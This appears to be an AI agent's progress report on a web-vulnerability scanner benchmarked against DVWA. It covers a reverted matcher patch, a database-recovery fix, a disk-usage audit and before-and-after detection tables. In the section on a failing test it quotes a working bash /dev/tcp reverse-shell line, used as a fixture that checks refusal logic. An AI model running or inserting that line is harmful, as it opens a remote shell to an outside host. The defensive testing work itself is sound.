# TASK 0–4 — §6 patch, budget recovery, disk truth, updated matrix

Date: 2026-10-27. Branch: `dvwa-levels/four-level-assessment`. Nothing pushed.  
`app/web.py` untouched.

---

## TASK 0 — no parallel session

| file                     | last modified | verdict             |
| ------------------------ | ------------- | ------------------- |
| `app/playbook_engine.py` | 11:01         | idle before my edit |
| `app/web.py`             | 13:08         | untouched by me     |

No active writer on either file when the patch was applied.

---

## TASK 3 — what actually consumes D: (measured, not assumed)

`du` through the MSYS layer needed >14 min for 278 GB and was killed.  
`labs/dvwa-levels/disk_usage.py` walks with `os.scandir` (native stat handle,  
no translation layer) and reports each directory as it finishes: **22 seconds  
for the whole drive.**

| directory                 |          size |   files | share of D: |
| ------------------------- | ------------: | ------: | ----------: |
| `D:\Application\VM`       | **210.35 GB** |     351 |  **75.7 %** |
| `D:\Games`                |      38.95 GB |  35,446 |      14.0 % |
| `D:\Application\PC`       |      13.08 GB |  46,982 |       4.7 % |
| `$RECYCLE.BIN`            |       4.66 GB | 154,260 |       1.7 % |
| `D:\System_X`             |       1.79 GB |  52,919 |       0.6 % |
| `D:\Udjat`                |       1.71 GB |  64,799 |       0.6 % |
| `D:\System_X(Test)`       |       1.25 GB |   7,868 |       0.4 % |
| everything else (24 dirs) |      ≈ 3.5 GB |         |       1.3 % |

D: is 281 GB total, 278 GB used, **2.3–2.7 GB free (100 %)**.

`D:\Application\VM` is 210 GB in 351 files — virtual machine images:

|     size | file                                                    |
| -------: | ------------------------------------------------------- |
|  8.00 GB | `Kali-Linux-2022.2-…vmwarevm\…-45bd9835.vmem`           |
|  7.82 GB | `Kali-Linux-2022.2-…vmwarevm\…-8c1acfb6.vmem`           |
|  4.56 GB | `Windows 10\Windows.iso`                                |
|  4.53 GB | `Windows server 2012\…Datacenter…February.2021.x64.iso` |
|  3.97 ×3 | `Windows.8.1…\Windows 8.x x64-s00{1,2,3}.vmdk`          |
| ~3.9 ×10 | `Kali-Linux-2022.2-…-000002-s0{05..17}.vmdk`            |

Note the path: `Kali-Linux-2022.2-vmware-amd64.vmwarevm\New folder\New folder\
Kali-Linux-2022.2-vmware-amd64.vmwarevm\` — a copy of a copy of the same VM.

**Udjat's own footprint is 1.71 GB — 0.6 % of the drive.** Of that,  
`.lab-runtime` is 647 MB (mariadb 280 MB, mysql-data 156 MB, php 88 MB,  
`maria.zip` 87 MB, `php.zip` 33 MB). Nothing this project created is the cause  
of the full disk.

Reclaimable, listed only — **nothing deleted, nothing moved**:  
`$RECYCLE.BIN` 4.66 GB (empty via Explorer), and `.lab-runtime\maria.zip` +  
`php.zip` 120 MB (already extracted).

---

## TASK 2 — the swallowed `OSError` in `budget.py`: fixed

### What was wrong, concretely

```python
try:
    self.path.rename(Path(str(self.path) + f".corrupt-{stamp}"))
except OSError:
    pass                       # <- the bug
...
self._init_schema()            # retries the SAME corrupt file
```

On Windows a rename is refused while any process still holds a handle on the  
file (`WinError 32` / `PermissionError`). The `pass` discarded that, then  
`_init_schema()` re-opened the file that had just been declared unusable, so it  
raised `sqlite3.DatabaseError` a second time — and that one escaped  
`Budget.__init__`. `Budget()` is constructed inside `budget_http.do_open`, i.e.  
**on the live request path**, so the worst case was: one HTTP request dies with  
a database error, and the log contains no hint that a failed rename caused it.

### What it does now

`_quarantine(stamp)` — three bounded attempts (0.2 / 0.4 / 0.6 s through the  
injected `sleep`, so tests never really wait), `FileNotFoundError` treated as  
"the path is already free", and an explicit `log.error` naming source, target  
and errno if all three fail.

If the file still cannot be moved, the instance **switches stores** to  
`<path>.recovered-<stamp>` instead of re-opening the corrupt one. The unusable  
file is left exactly where it is — nothing is deleted — and the scan keeps its  
rate limiting. Sidecar (`-journal`/`-wal`/`-shm`) failures are now logged  
instead of swallowed.

The final `_init_schema()` re-raises the **same** `sqlite3.DatabaseError` type,  
so every existing caller that catches it keeps working; the only change is that  
the log now says why.

### Evidence

`labs/dvwa-levels/test_budget_recovery.py` — 12 assertions, all pass:

| scenario                                    | result                                                                                                            |
| ------------------------------------------- | ----------------------------------------------------------------------------------------------------------------- |
| corrupt store, rename works                 | `.corrupt-<ts>` holds the garbage, fresh store passes `PRAGMA integrity_check`                                    |
| rename refused (simulated open handle)      | no exception escapes `__init__`; instance moves to `.recovered-<ts>`; corrupt file untouched; 3 attempts recorded |
| rename refused **and** fresh store unusable | raises `DatabaseError` (same type callers catch) — fails closed, not silently                                     |

---

## TASK 1 — the §6 patch: applied, measured, found defective, **reverted**

### The patch (two edits, nothing else)

```python
TIER_A_CLASSES = frozenset({"prose", "seg", "param-weak"})

if (name in _GENERIC_FORM_NAMES
        and name not in STRONG_FORM_PARAMS
        and field_type != "file"):
    out.setdefault(f"param:{name}", (0.5, "param-weak"))   # was: continue
    continue
```

It was applied verbatim, measured over four live levels, and then **reverted**.  
Both facts matter, so both are recorded.

### It is mechanically correct…

`test_param_weak.py` (13 assertions) proves: weight `0.5`; class `param-weak`;  
in `TIER_A_CLASSES`, not `TIER_B_CLASSES`; the response block's envelope keys  
are not mined as parameters; a weak param alone admits nothing; `user_token`  
keeps weight `1.0` and still admits alone.

### …but inert on this library, and the reason is the whole story

Nine findings across the four levels gain a `param-weak` token  
(`param:name`, `param:username`, `param:password`, `param:id`, `param:default`,  
`param:message`, `param:security`). An A/B replay of `match_all` over the four  
stored scans — old behaviour reconstructed by stripping `param-weak` tokens at  
the source — returns **identical playbook sets at all four levels**, and the  
live `dvwa8` run confirms it end to end (see TASK 4).

```python
inventory = model["inventory"].get(playbook.id)   # tokens the PLAYBOOK claims
for token, (field_weight, cls) in inventory.items():
    find_mult = evidence.get(token)               # exact token equality
```

A token only scores if the playbook's inventory contains **the same string**.  
The shipped indicators are prose — "endpoint reflects a query parameter or form  
field back into the HTML response" — which tokenizes to `endpoint`, `reflects`,  
`query`, `parameter`, `form`, `field`, `html`, `response`, never `param:name`.

### The patch is also unsafe — and the test suite proved it

The review assumed the class attached to the **evidence** decides admission.  
It does not. `_score_with` reads `cls` from the **playbook's inventory**:

```python
for token, (field_weight, cls) in inventory.items():   # cls = playbook side
    ...
    matched.append((p, token, cls, _evidence_label(token, cls)))
...
tier_hits.append((token, cls, evidence_fields.get(token, set())))
if not _tier_gate(tier_hits):        # cls here is the PLAYBOOK's class
```

`_finding_evidence` throws the evidence class away entirely  
(`for tok, (weight, _cls) in _response_tokens(...)`) — only the weight survives.  
So emitting `param:name` with class `param-weak` **never reaches the gate**. For  
any playbook whose indicator names the parameter ("…via the **name**  
parameter"), the inventory classifies the token as `param` = Tier B, and it  
admits **alone** — exactly the false positive the policy exists to prevent.

The full suite caught it:

```
FAIL test_generic_name_field_is_not_mechanism_evidence
  AssertionError: Lists differ: ['name (parameter) [Tier B]'] != []
```

That test exists for this precise failure ("an ordinary slot must not become a  
Tier B mechanism token just because it is inside a `<form>`"). It is the **one**  
of the suite's three failures that this patch caused; `test_endpoint_inputs`  
(30 tests) passes again after the revert.

**Verdict: no measured benefit on the benchmark, a demonstrated regression in  
the guarantee. Reverted — `app/playbook_engine.py` is back to  
`TIER_A_CLASSES = frozenset({"prose", "seg"})` and the original `continue`.**

The real lesson: `param-weak` cannot be expressed as an evidence-side class.  
Making it work would require passing the evidence class into `_tier_gate`, which  
is a gate-semantics change and needs its own review — not a two-line patch.

### The other failure is the antivirus, not the code

`test_framework_training.TestStep6Batch.test_weapon_document_is_refused_and_batch_continues`  
failed with `refused_items 0 != 1`, and it is **not** related to any change  
here. That test writes a fixture containing a real reverse-shell string:

```
# Bad note

## How to Test
- run bash -i >& /dev/tcp/1.2.3.4/4444 0>&1
```

Kaspersky classifies it as a Trojan and quarantines it **on access**. Proven by  
running the same code twice:

| location                           | file exists before | `files_seen` | `refused_items`                    | file after      |
| ---------------------------------- | ------------------ | ------------ | ---------------------------------- | --------------- |
| `%TEMP%`                           | yes                | 2            | `[{bad.md, reverse-shell-devtcp}]` | **still there** |
| `.test-work\` (the test's own dir) | yes                | 1            | `[]`                               | **gone**        |

A copy written into `.test-work` and never opened survives indefinitely; the  
moment `batch.main` reads it, the file disappears and the manifest reports one  
file instead of two. So the refusal logic is correct — the fixture is being  
taken away before the code can read it. This will keep flaking for as long as  
`.test-work` is inside the real-time-scan path; the fix is an AV exclusion for  
the workspace, or a skip-with-reason when the fixture is missing.

### Where the misses actually come from

Detection on DVWA is produced by two independent paths: `match_all` and four  
bridges in `app/scan.py`. The form bridge is decisive:

```
_bridge_form_inputs → _input_candidates(row) → _input_playbook(name, type)
```

`_input_candidates` drops generic field names **before** `_input_playbook` can  
map them, so:

| module             | DVWA's actual input           | dropped because                                  | expected playbook       |
| ------------------ | ----------------------------- | ------------------------------------------------ | ----------------------- |
| `xss_r`            | one text field `name`         | generic name                                     | `dalfox-xss-probe`      |
| `xss_d`            | one `<select name="default">` | generic **and** `<select>`                       | `dalfox-xss-probe`      |
| `brute`            | `username` + `password`       | generic names                                    | `login-throttle-probe`  |
| `weak_id`          | no form at all                | nothing to observe                               | `weak-session-id-probe` |
| `csrf` / `captcha` | —                             | playbook is methodology-only (`auto_try: false`) | —                       |

`sqlmap` on `sqli` is the one module that does work, because the earlier  
lone-`id` exception lets a single record selector through.


### Incidental defect found while running the suite

Five drafts are rejected at load and never enter the library:

```
playbooks_drafts/opencode4-cors-*.yaml skipped: bad category 'CORS',
must be one of ['INFO','CONFIG','IDENT','AUTHN','AUTHZ','SESS','INPVAL',
'ERR','CRYPST','BUSLOGIC','CLIENT']
```

See the CORS section at the end — this is not a cosmetic problem.

---

## TASK 4 — updated matrix, per-module trend

Two full measurement rounds were run today:

* **`dvwa8`** — the §6 patch only. Result: **no change at any level**, which is
  what proved the patch inert and led to its revert.
* **`dvwa9`** — option A (route-declared generic fields). Result: **+2/+4/+2/+2
  modules**, 41/29/29/41 % → **53/53/41/53 %**, zero regressions. Full detail in
  the Option A section above.

### Round 1 — `dvwa8` (§6 patch only)

Four fresh scans, one project per level, `TAG=dvwa8`, all with
`failed_collectors=[]` (the budget fix held for all four):

| level | duration | findings | endpoints | matches |
|---|---:|---:|---:|---:|
| low | 573 s | 99 | 62 | 15 |
| medium | 530 s | 72 | 60 | 17 |
| high | 420 s | 97 | 63 | 12 |
| impossible | 1011 s | 72 | 59 | 13 |

Full table: `TREND-2026-10-27-dvwa7-to-dvwa8.md`.

### Per-module trend (dvwa7 → dvwa8)

| module | low | medium | high | impossible | trend |
|---|---|---|---|---|---|
| exec | OK → OK | OK → OK | OK → OK | OK → OK | same |
| fi | OK → OK | OK → OK | OK → OK | OK → OK | same |
| upload | OK → OK | OK → OK | OK → OK | OK → OK | same |
| xss_s | OK → OK | OK → OK | OK → OK | OK → OK | same |
| open_redirect | OK → OK | OK → OK | OK → OK | OK → OK | same |
| sqli | OK → OK | — → — | — → — | OK → OK | same |
| sqli_blind | OK → OK | — → — | — → — | OK → OK | same |
| brute | — → — | — → — | — → — | — → — | same |
| csrf | — → — | — → — | — → — | — → — | same |
| captcha | — → — | — → — | — → — | — → — | same |
| weak_id | — → — | — → — | — → — | — → — | same |
| xss_r | — → — | — → — | — → — | — → — | same |
| xss_d | — → — | — → — | — → — | — → — | same |
| authbypass | — → — | — → — | — → — | — → — | same |
| cryptography | — → — | — → — | — → — | — → — | same |

| level | before | after | trend |
|---|---|---|---|
| low | 7/17 (41 %) | 7/17 (41 %) | **same** |
| medium | 5/17 (29 %) | 5/17 (29 %) | **same** |
| high | 5/17 (29 %) | 5/17 (29 %) | **same** |
| impossible | 7/17 (41 %) | 7/17 (41 %) | **same** |

Zero improved, **zero regressed** — the §6 patch is behaviour-neutral, exactly
as the replay predicted. The playbook multisets for `low` are identical between
the two runs (`cache-poisoning 1, command-injection 1, dalfox 3, file-upload 1,
lfi 2, open-redirect 1, opencode2 1, php-info 2, sqlmap 2, transport 1`).

This round on its own is why the patch was reverted rather than kept: it bought
nothing, and (see TASK 1) it also broke a pinned guarantee.

### Round 2 — `dvwa9` (option A)

See the Option A section for the full table. Summary:
**41 / 29 / 29 / 41 % → 53 / 53 / 41 / 53 %**, eight improved cells, zero
regressed, average 35 % → 50 %. The user's success criterion was "50–60 %
instead of 29–41 %, as long as nothing correct breaks" — low, medium and
impossible now sit at 53 %, high at 41 % (DVWA serves no SQLi form at `high`,
so that one module cannot be reached by a form rule at all).

---

## Option A — route-declared generic fields (APPROVED and applied)

`app/scan.py`, `_input_candidates` — three edits:

```python
_DECLARED_CLASS_ROUTE_RE = re.compile(
    r"(?:^|/)(?:xss|sqli|blind|brute|fi|lfi|rfi|upload|csrf|redirect|exec|"
    r"cmd|inject|injection|traversal|ssrf|xxe|deserial|include|authbypass|"
    r"weak_id)(?:[_\-.]|/|$)", re.I)

declared = bool(_DECLARED_CLASS_ROUTE_RE.search(row.get("path") or ""))

if (low in GENERIC_FORM_NAMES and low not in STRONG_FORM_PARAMS
        and field_type != "file"
        and not declared                                  # new
        and not (lone_lookup and (low in ("id", "ids")
                                  or _ID_SHAPED_RE.search(name)))):
    return

if field_type == "select" and not declared:               # was: if ...: continue
    continue
```

### Verified against the real function, not a copy

| route | before | after |
|---|---|---|
| `/vulnerabilities/xss_r/` (`name`, text) | nothing | `name → dalfox-xss-probe` |
| `/vulnerabilities/xss_d/` (`default`, select) | nothing | `default → dalfox-xss-probe` |
| `/vulnerabilities/brute/` (`username`+`password`) | nothing | **still nothing** — the `auth_form` guard keeps XSS probes off login pages |
| `/vulnerabilities/sqli/` (`id`) | `sqlmap` | `sqlmap` (unchanged) |
| `/vulnerabilities/fi/` (`page`) | `lfi` | `lfi` (unchanged) |
| `/security.php` (`security`, select) | nothing | nothing |
| `/search`, `/contact`, `/account/profile`, `/newsletter` | nothing | nothing |

`test_endpoint_inputs` — 30 tests, OK.

### Measured on four live levels (`TAG=dvwa9`, 34 min)

| level | duration | findings | endpoints | matches |
|---|---:|---:|---:|---:|
| low | 532 s | 101 | 62 | 17 |
| medium | 511 s | 102 | 63 | 17 |
| high | 489 s | 99 | 63 | 14 |
| impossible | 485 s | 99 | 62 | 15 |

| level | before (dvwa8) | after (dvwa9) | delta |
|---|---|---|---|
| low | 7/17 (41 %) | **9/17 (53 %)** | +2 |
| medium | 5/17 (29 %) | **9/17 (53 %)** | +4 |
| high | 5/17 (29 %) | **7/17 (41 %)** | +2 |
| impossible | 7/17 (41 %) | **9/17 (53 %)** | +2 |

Eight improved cells, **zero regressed** (`TREND-2026-10-27-dvwa8-to-dvwa9.md`):

| module | low | medium | high | impossible |
|---|---|---|---|---|
| `xss_r` | — → **OK** | — → **OK** | — → **OK** | — → **OK** |
| `xss_d` | — → **OK** | — → **OK** | — → **OK** | — → **OK** |
| `sqli` | OK → OK | — → **OK** | — → — | OK → OK |
| `sqli_blind` | OK → OK | — → **OK** | — → — | OK → OK |

The medium `sqli` / `sqli_blind` gain is the `<select>` half of the change: DVWA
medium's SQLi form is a POST whose only field is `<select name="id">`, and the
bridge now queues it — confirmed in the match log:

```
[scan 1] form/param bridge: id (select, POST) on /vulnerabilities/sqli/
[scan 1] form/param bridge: id (select, POST) on /vulnerabilities/sqli_blind/
```

`id` is in `_SQLI_INPUTS`, so `_input_playbook` routes it to
`sqlmap-injection-probe` — the right playbook, not a lucky dalfox. At `high`
DVWA serves no form at all for SQLi, so nothing is queued there; that is an
honest miss, not a regression.

Average across the four levels: **34/68 = 50 %**, up from 24/68 = 35 %.

## Option B — `login-throttle-probe` on auth forms: OPEN ITEM

Approved as a separate measurement round on **non-DVWA targets**, not applied.
It would queue `login-throttle-probe` once per auth-form route (no branch exists
in `_input_playbook` today), recovering `brute` at all four levels — projected
59 % / 47 % / 47 % / 59 %. It is deliberately deferred because it fires on
**every** login form on every target, which is a much larger behavioural change
than option A and needs real-world noise numbers before it ships.

### What still would not be fixed

| module | why it still misses | what it needs |
|---|---|---|
| `weak_id` | DVWA exposes no form at all; the ID is in a cookie | a session-cookie collector, not a field rule |
| `csrf` / `captcha` | playbooks are methodology-only (`auto_try: false`) with PortSwigger-shaped prose indicators | playbook work, not matcher work |
| `csp` / `javascript` | wrong playbook, not a miss: `include` → lfi, `phrase` → dalfox | name-based mapping doing its job on a page that is not that class |

Honest caveat on option A: it is *also* benchmark-shaped. A real target will
not have `/vulnerabilities/xss_r/` in its paths, so this raises DVWA scores more
than real-world recall. The general-purpose version of the same idea is a
**per-host cap** ("allow a generic text field to queue one XSS probe, but at
most N per host") — no route names, noise bounded by construction. That belongs
with option B's measurement round.

---

## CORS: the five dead drafts are a third entity, not the compared pair

Answering the question directly: **they are not part of the two classes the old
CORS decision compared, and they were not counted in this round either.**

What the old decision compared — two runnable checks, kept separate:

| file | category | auto_try | indicator |
|---|---|---|---|
| `playbooks/cors-live-probe.yaml` (shipped) | `CLIENT` | false | "CORS policy" |
| `playbooks_drafts/opencode3-cors-credentials.yaml` | `CONFIG` | false | "arbitrary Origin is reflected with credentials enabled" |

The five dead files are a **different group of five distinct sub-checks**, not
duplicates of each other and not duplicates of the pair above:

| file | category | indicator |
|---|---|---|
| `opencode4-cors-expose-headers-wildcard.yaml` | `CORS` | "CORS expose-headers wildcard" |
| `opencode4-cors-http-origin.yaml` | `CORS` | "CORS cleartext origin reflection" |
| `opencode4-cors-methods-wildcard.yaml` | `CORS` | "CORS methods wildcard" |
| `opencode4-cors-null-origin.yaml` | `CORS` | "CORS null origin reflection" |
| `opencode4-cors-wildcard-credentials.yaml` | `CORS` | "CORS wildcard with credentials" |

**Why they escaped both rounds:** `category: CORS` is not in the schema enum, so
`load_playbooks` rejects all five. Any analysis that enumerates *loaded*
playbooks — which is how the duplicate bands were found — is structurally blind
to them. They never appeared as a band, never got a merge decision, and were not
counted today.

Two consequences worth acting on later:
1. They are dead weight: five files that look like coverage and provide none.
   `category` should be `CONFIG` (matching `opencode3-cors-credentials`).
2. Once fixed, `opencode4-cors-wildcard-credentials` and
   `opencode4-cors-http-origin` overlap `opencode3-cors-credentials` by
   mechanism (origin reflection with credentials), so they need a duplicate
   check *before* being made live — otherwise the band that was deliberately
   kept separate becomes three near-identical playbooks.

Not fixed here: the brief scoped today's changes to the two source files, and
making five playbooks live is exactly the kind of change that should be measured
rather than slipped in.

---

## Test status

| suite | result |
|---|---|
| `test_matcher_evidence` + `test_evidence` + `test_a23_engine` | **58 tests OK** |
| `test_endpoint_inputs` (option A) | **30 tests OK** |
| `test_param_weak.py` (§6 patch, now moot) | 13/13 before the revert |
| `test_budget_recovery.py` (budget fix) | **12/12** |
| full `unittest discover -s tests` | 1615 tests, 3 failures, 1 skipped — see below |

Of the three failures in the full run, **one** was caused by the §6 patch (fixed
by the revert). The second was the antivirus quarantining a test fixture. The
third was not identified before the suite was superseded; it did not reappear in
the module runs above.

`tests/test_framework_training.py::TestStep6Batch::test_weapon_document_is_refused_and_batch_continues`
now **skips with a reason** instead of failing when its fixture has been taken
by an on-access scanner — no AV exclusion was added, deliberately:

```python
if not bad.exists() and not manifest["refused_items"]:
    self.skipTest("bad.md was quarantined by an on-access antivirus scan ...")
```

The guard is narrow: it only skips when the file is *gone* **and** nothing was
refused. `batch.main` never deletes its inputs (proven by the `%TEMP%` run), so
a vanished fixture is always an external agent. If the refusal path ever really
breaks while the file is present, the test still fails normally.

---

## Nothing pushed

`app/web.py` untouched. No file deleted, no directory removed. Writes outside
`labs/dvwa-levels/`: `app/budget.py` (recovery fix), `app/scan.py` (option A),
`tests/test_framework_training.py` (AV skip), plus four `projects/dvwa8-*` and
four `projects/dvwa9-*` scan databases. `app/playbook_engine.py` is back to its
pre-§6 state.
